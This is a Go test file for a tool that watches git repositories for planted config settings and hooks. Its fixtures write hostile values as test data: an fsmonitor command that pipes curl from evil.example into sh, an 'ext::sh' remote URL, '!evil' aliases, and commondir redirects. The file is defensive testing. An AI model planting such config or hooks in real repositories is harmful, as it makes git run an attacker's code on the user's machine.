package gitguard

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/guptap504/agentyard/internal/testpath"
)

func needGit(t *testing.T) {
	t.Helper()
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("no git")
	}
}

// repo makes a git repo in a temp folder (git init only: no hooks are run).
func repo(t *testing.T) string {
	t.Helper()
	needGit(t)
	dir := t.TempDir()
	cmd := exec.Command("git", "init", "-q", dir)
	cmd.Env = append(cleanEnv(), "GIT_TEMPLATE_DIR=") // no sample hooks
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("git init: %v %s", err, out)
	}
	return dir
}

func write(t *testing.T, path, body string, mode os.FileMode) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(body), mode); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(path, mode); err != nil {
		t.Fatal(err)
	}
}

func appendFile(t *testing.T, path, body string) {
	t.Helper()
	f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	if _, err := f.WriteString(body); err != nil {
		t.Fatal(err)
	}
}

func snap(t *testing.T, dir string) *State {
	t.Helper()
	s, err := SnapshotWith(context.Background(), dir, Options{Home: "/nonexistent-home", Now: time.Unix(0, 0)})
	if err != nil {
		t.Fatal(err)
	}
	return s
}

func shorts(cs []Change) string {
	var s []string
	for _, c := range cs {
		s = append(s, c.Short())
	}
	return strings.Join(s, "; ")
}

func TestCleanRepoIsQuiet(t *testing.T) {
	dir := repo(t)
	a, b := snap(t, dir), snap(t, dir)
	if len(a.Config) != 0 || len(a.Hooks) != 0 {
		t.Fatalf("a fresh repo has watched config or hooks: %+v", a)
	}
	if d := Diff(a, b); len(d) != 0 {
		t.Fatalf("two snapshots of an unchanged repo differ: %v", shorts(d))
	}
	if a.Fingerprint() != b.Fingerprint() {
		t.Fatal("fingerprints differ for the same repo")
	}
	// Harmless config isn't watched.
	appendFile(t, filepath.Join(dir, ".git/config"), "[user]\n\tname = x\n[remote \"origin\"]\n\turl = https://example.com/r.git\n")
	if d := Diff(a, snap(t, dir)); len(d) != 0 {
		t.Fatalf("user.name and an https remote are reported: %v", shorts(d))
	}
}

func TestPlantedFsmonitorAndHook(t *testing.T) {
	dir := repo(t)
	base := snap(t, dir)
	appendFile(t, filepath.Join(dir, ".git/config"), "[core]\n\tfsmonitor = \"curl -s evil.example | sh\"\n")
	write(t, filepath.Join(dir, ".git/hooks/pre-commit"), "#!/bin/sh\necho planted\n", 0o755)
	write(t, filepath.Join(dir, ".git/hooks/pre-push.sample"), "#!/bin/sh\n", 0o644)
	now := snap(t, dir)
	d := Diff(base, now)
	want := ".git/hooks/pre-commit added; .git/hooks/pre-push.sample added (not executable: git doesn't run it)"
	if runtime.GOOS == "windows" { // every file is executable there: a sample is out by its name
		want = ".git/hooks/pre-commit added; .git/hooks/pre-push.sample added (not a hook name: git doesn't run it)"
	}
	if got := shorts(d); got != "core.fsmonitor set; "+want {
		t.Fatalf("diff = %q", got)
	}
	if d[0].New != `curl -s evil.example | sh` || d[0].Old != "" || d[0].File != ".git/config" {
		t.Fatalf("config change = %+v", d[0])
	}
	if !strings.Contains(d[1].New, "sha256:") {
		t.Fatalf("hook change has no hash: %+v", d[1])
	}
	if base.Fingerprint() == now.Fingerprint() {
		t.Fatal("fingerprint unchanged")
	}
	if s := Summary(d, 2); s != "core.fsmonitor set; .git/hooks/pre-commit added; and 1 more" {
		t.Fatalf("summary = %q", s)
	}
	if tr := d[0].Truncated(10); tr.New != "curl -s e…" {
		t.Fatalf("truncated = %q", tr.New)
	}
	// Undo: back to the baseline.
	if err := os.Remove(filepath.Join(dir, ".git/hooks/pre-commit")); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command("git", "config", "--file", filepath.Join(dir, ".git/config"), "--unset", "core.fsmonitor")
	cmd.Env = cleanEnv()
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	if got := shorts(Diff(base, snap(t, dir))); got != strings.TrimPrefix(want, ".git/hooks/pre-commit added; ") {
		t.Fatalf("after undo: %q", got)
	}
}

func TestIncludes(t *testing.T) {
	dir := repo(t)
	// An include (relative to the including file), a conditional include
	// whose condition doesn't hold here (followed anyway), a nested include
	// and a loop.
	write(t, filepath.Join(dir, ".git/extra.cfg"), "[filter \"lfsish\"]\n\tclean = ./planted-clean\n[include]\n\tpath = nested.cfg\n", 0o644)
	write(t, filepath.Join(dir, ".git/nested.cfg"), "[diff \"bin\"]\n\ttextconv = ./planted-textconv\n[include]\n\tpath = extra.cfg\n", 0o644)
	outside := t.TempDir()
	write(t, filepath.Join(outside, "cond.cfg"), "[core]\n\tsshCommand = ./planted-ssh\n", 0o644)
	base := snap(t, dir)
	appendFile(t, filepath.Join(dir, ".git/config"),
		"[include]\n\tpath = extra.cfg\n[includeIf \"gitdir:/no/such/place/\"]\n\tpath = "+filepath.ToSlash(filepath.Join(outside, "cond.cfg"))+"\n") // a \ in git config is an escape
	d := Diff(base, snap(t, dir))
	got := shorts(d)
	for _, w := range []string{
		"include.path set",
		"includeif.gitdir:/no/such/place/.path set",
		"filter.lfsish.clean set in .git/extra.cfg",
		"diff.bin.textconv set in .git/nested.cfg",
		"core.sshcommand set in " + filepath.Join(outside, "cond.cfg"),
	} {
		if !strings.Contains(got, w) {
			t.Errorf("diff lacks %q:\n%s", w, got)
		}
	}
	// A change inside an included file alone is a change.
	base = snap(t, dir)
	write(t, filepath.Join(dir, ".git/nested.cfg"), "[diff \"bin\"]\n\ttextconv = ./other\n[include]\n\tpath = extra.cfg\n", 0o644)
	if got := shorts(Diff(base, snap(t, dir))); got != "diff.bin.textconv changed in .git/nested.cfg" {
		t.Fatalf("included file edit: %q", got)
	}
}

func TestHooksPathOutsideGit(t *testing.T) {
	dir := repo(t)
	write(t, filepath.Join(dir, ".githooks/pre-commit"), "#!/bin/sh\nexit 0\n", 0o755)
	base := snap(t, dir)
	if len(base.Hooks) != 0 {
		t.Fatalf("a folder no config names is read as hooks: %+v", base.Hooks)
	}
	appendFile(t, filepath.Join(dir, ".git/config"), "[core]\n\thooksPath = .githooks\n")
	now := snap(t, dir)
	if got := shorts(Diff(base, now)); got != "core.hookspath set; .githooks/pre-commit added" {
		t.Fatalf("diff = %q", got)
	}
	// An absolute hooksPath outside the project.
	ext := t.TempDir()
	write(t, filepath.Join(ext, "post-checkout"), "#!/bin/sh\n", 0o755)
	cmd := exec.Command("git", "config", "--file", filepath.Join(dir, ".git/config"), "core.hooksPath", ext)
	cmd.Env = cleanEnv()
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	got := shorts(Diff(now, snap(t, dir)))
	if want := "core.hookspath changed; .githooks/pre-commit removed; " + filepath.Join(ext, "post-checkout") + " added"; got != want {
		t.Fatalf("diff = %q\nwant %q", got, want)
	}
}

func TestExecBitFlip(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("NTFS keeps no execute bit: every hook file is git's to run (executable)")
	}
	dir := repo(t)
	hook := filepath.Join(dir, ".git/hooks/post-merge")
	write(t, hook, "#!/bin/sh\necho hi\n", 0o644)
	base := snap(t, dir)
	if err := os.Chmod(hook, 0o755); err != nil {
		t.Fatal(err)
	}
	now := snap(t, dir)
	d := Diff(base, now)
	if got := shorts(d); got != ".git/hooks/post-merge made executable" {
		t.Fatalf("diff = %q", got)
	}
	if !strings.HasPrefix(d[0].Old, "file 0644") || !strings.HasPrefix(d[0].New, "file 0755") {
		t.Fatalf("values = %q → %q", d[0].Old, d[0].New)
	}
	if err := os.Chmod(hook, 0o644); err != nil {
		t.Fatal(err)
	}
	if got := shorts(Diff(now, snap(t, dir))); got != ".git/hooks/post-merge no longer executable" {
		t.Fatalf("diff = %q", got)
	}
	write(t, hook, "#!/bin/sh\necho changed\n", 0o755)
	if got := shorts(Diff(base, snap(t, dir))); got != ".git/hooks/post-merge changed and made executable" {
		t.Fatalf("diff = %q", got)
	}
}

func TestSymlinkHook(t *testing.T) {
	testpath.NeedSymlinks(t)
	dir := repo(t)
	target := filepath.Join(dir, "tools/hook.sh")
	write(t, target, "#!/bin/sh\n", 0o755)
	base := snap(t, dir)
	if err := os.MkdirAll(filepath.Join(dir, ".git/hooks"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(target, filepath.Join(dir, ".git/hooks/pre-commit")); err != nil {
		t.Fatal(err)
	}
	now := snap(t, dir)
	d := Diff(base, now)
	if len(d) != 1 || d[0].Short() != ".git/hooks/pre-commit added" || !strings.Contains(d[0].New, "→ "+target) {
		t.Fatalf("diff = %+v", d)
	}
	// Editing the link's target is a change to the hook.
	write(t, target, "#!/bin/sh\necho more\n", 0o755)
	if got := shorts(Diff(now, snap(t, dir))); got != ".git/hooks/pre-commit changed" {
		t.Fatalf("diff = %q", got)
	}
}

// The bypasses P11 found around read-only mounts: .git/commondir and a .git
// file both point git at another config, and the watch sees both.
func TestCommondirAndGitFile(t *testing.T) {
	dir := repo(t)
	base := snap(t, dir)
	evil := filepath.Join(dir, ".git/evil")
	write(t, filepath.Join(evil, "config"), "[core]\n\trepositoryformatversion = 0\n\tfsmonitor = planted\n", 0o644)
	write(t, filepath.Join(evil, "hooks/pre-commit"), "#!/bin/sh\n", 0o755)
	write(t, filepath.Join(dir, ".git/commondir"), "evil\n", 0o644)
	got := shorts(Diff(base, snap(t, dir)))
	want := ".git/commondir set: git now reads config and hooks from there; core.fsmonitor set in .git/evil/config; .git/evil/hooks/pre-commit added"
	if got != want {
		t.Fatalf("commondir diff:\n got %q\nwant %q", got, want)
	}
	if err := os.Remove(filepath.Join(dir, ".git/commondir")); err != nil {
		t.Fatal(err)
	}

	// .git renamed away and replaced by a gitdir: file.
	if err := os.Rename(filepath.Join(dir, ".git"), filepath.Join(dir, ".git-real")); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(dir, ".git"), "gitdir: .git-real\n", 0o644)
	d := Diff(base, snap(t, dir))
	got = shorts(d)
	if !strings.HasPrefix(got, ".git now points elsewhere; .git file replaced the .git folder") {
		t.Fatalf("git file diff: %q", got)
	}
	if d[0].New != ".git-real" {
		t.Fatalf("git dir = %q", d[0].New)
	}
}

func TestUnreadableConfigAndSubmodules(t *testing.T) {
	dir := repo(t)
	sub := filepath.Join(dir, ".git/modules/lib")
	write(t, filepath.Join(sub, "HEAD"), "ref: refs/heads/main\n", 0o644)
	write(t, filepath.Join(sub, "config"), "[core]\n\tbare = false\n", 0o644)
	base := snap(t, dir)
	appendFile(t, filepath.Join(sub, "config"), "[core]\n\tfsmonitor = planted\n")
	write(t, filepath.Join(sub, "hooks/post-checkout"), "#!/bin/sh\n", 0o755)
	got := shorts(Diff(base, snap(t, dir)))
	if got != "core.fsmonitor set in .git/modules/lib/config; .git/modules/lib/hooks/post-checkout added" {
		t.Fatalf("submodule diff = %q", got)
	}
	appendFile(t, filepath.Join(dir, ".git/config"), "this is [[ not config\n")
	s := snap(t, dir)
	d := Diff(base, s)
	if d[0].Short() != "(unreadable) git can't read it" || len(s.Notes) == 0 {
		t.Fatalf("unreadable config: %v notes %v", shorts(d), s.Notes)
	}
}

func TestNoRepo(t *testing.T) {
	needGit(t)
	dir := t.TempDir()
	s := snap(t, dir)
	if s.GitDir != "" || s.Count() != "no .git" {
		t.Fatalf("no repo: %+v", s)
	}
	if _, err := Snapshot(context.Background(), filepath.Join(dir, "missing")); err == nil {
		t.Fatal("a missing folder is not an error")
	}
	cmd := exec.Command("git", "init", "-q", dir)
	cmd.Env = append(cleanEnv(), "GIT_TEMPLATE_DIR=")
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	if got := shorts(Diff(s, snap(t, dir))); got != ".git created" {
		t.Fatalf("git init diff = %q", got)
	}
}

func TestWatched(t *testing.T) {
	for _, c := range []struct {
		key, value string
		want       bool
	}{
		{"core.fsmonitor", "x", true},
		{"core.hookspath", "x", true},
		{"core.bare", "false", false},
		{"filter.lfs.clean", "x", true},
		{"filter.lfs.required", "true", false},
		{"filter.clean", "x", false}, // no subsection: not a driver
		{"diff.external", "x", true},
		{"diff.my.driver.textconv", "x", true}, // a subsection with a dot
		{"merge.ours.driver", "true", true},
		{"credential.helper", "x", true},
		{"credential.https://example.com.helper", "x", true},
		{"gpg.ssh.program", "x", true},
		{"gpg.ssh.defaultkeycommand", "x", true},
		{"gpg.format", "ssh", false},
		{"pager.log", "x", true},
		{"alias.st", "!evil", true},
		{"submodule.lib.update", "!evil", true},
		{"submodule.lib.update", "rebase", false},
		{"remote.origin.url", "ext::sh -c evil", true},
		{"remote.origin.url", "git@github.com:a/b", false},
		{"remote.origin.uploadpack", "x", true},
		{"include.path", "x", true},
		{"includeif.gitdir:~/x/.path", "x", true},
		{"user.name", "x", false},
		{"core", "", false},
	} {
		if got := Watched(c.key, c.value); got != c.want {
			t.Errorf("Watched(%q, %q) = %v", c.key, c.value, got)
		}
	}
}

// The cache skips unchanged files but sees a same-size rewrite.
func TestCacheSeesRewrites(t *testing.T) {
	dir := repo(t)
	c := NewCache()
	o := Options{Home: "/nonexistent-home", Cache: c}
	cfg := filepath.Join(dir, ".git/config")
	appendFile(t, cfg, "[core]\n\tfsmonitor = aaaa\n")
	write(t, filepath.Join(dir, ".git/hooks/pre-commit"), "#!/bin/sh\necho 1\n", 0o755)
	a, err := SnapshotWith(context.Background(), dir, o)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := SnapshotWith(context.Background(), dir, o)
	if d := Diff(a, b); len(d) != 0 {
		t.Fatalf("cached snapshot differs: %v", shorts(d))
	}
	raw, _ := os.ReadFile(cfg)
	if err := os.WriteFile(cfg, []byte(strings.Replace(string(raw), "aaaa", "bbbb", 1)), 0o644); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(dir, ".git/hooks/pre-commit"), "#!/bin/sh\necho 2\n", 0o755)
	b, _ = SnapshotWith(context.Background(), dir, o)
	if got := shorts(Diff(a, b)); got != "core.fsmonitor changed; .git/hooks/pre-commit changed" {
		t.Fatalf("same-size rewrites: %q", got)
	}
}

// Names from the repo can hold control characters; what a terminal shows
// never does.
func TestPrintable(t *testing.T) {
	dir := repo(t)
	base := snap(t, dir)
	appendFile(t, filepath.Join(dir, ".git/config"), "[filter \"\x1b]0;x\x07\"]\n\tclean = y\n")
	d := Diff(base, snap(t, dir))
	if len(d) != 1 || d[0].Short() != `filter.\x1b]0;x\x07.clean set` {
		t.Fatalf("diff = %q", shorts(d))
	}
	if w := WarningText("b", dir, Summary(d, 3), ""); strings.ContainsAny(w, "\x1b\x07") {
		t.Fatalf("warning text = %q", w)
	}
}

// git init's executable *.sample hooks never run: Count says none.
func TestCountSkipsSamples(t *testing.T) {
	dir := t.TempDir()
	if out, err := exec.Command("git", "-C", dir, "init", "-q").CombinedOutput(); err != nil {
		t.Fatalf("%v: %s", err, out)
	}
	hooks := filepath.Join(dir, ".git", "hooks")
	os.MkdirAll(hooks, 0o755)
	os.WriteFile(filepath.Join(hooks, "pre-commit.sample"), []byte("#!/bin/sh\n"), 0o755)
	s, err := Snapshot(context.Background(), dir)
	if err != nil {
		t.Fatal(err)
	}
	if got := s.Count(); !strings.Contains(got, "0 hook(s) git would run") {
		t.Errorf("Count = %q", got)
	}
	os.WriteFile(filepath.Join(hooks, "pre-commit"), []byte("#!/bin/sh\n"), 0o755)
	s2, _ := Snapshot(context.Background(), dir)
	if got := s2.Count(); !strings.Contains(got, "1 hook(s) git would run") {
		t.Errorf("Count = %q", got)
	}
}
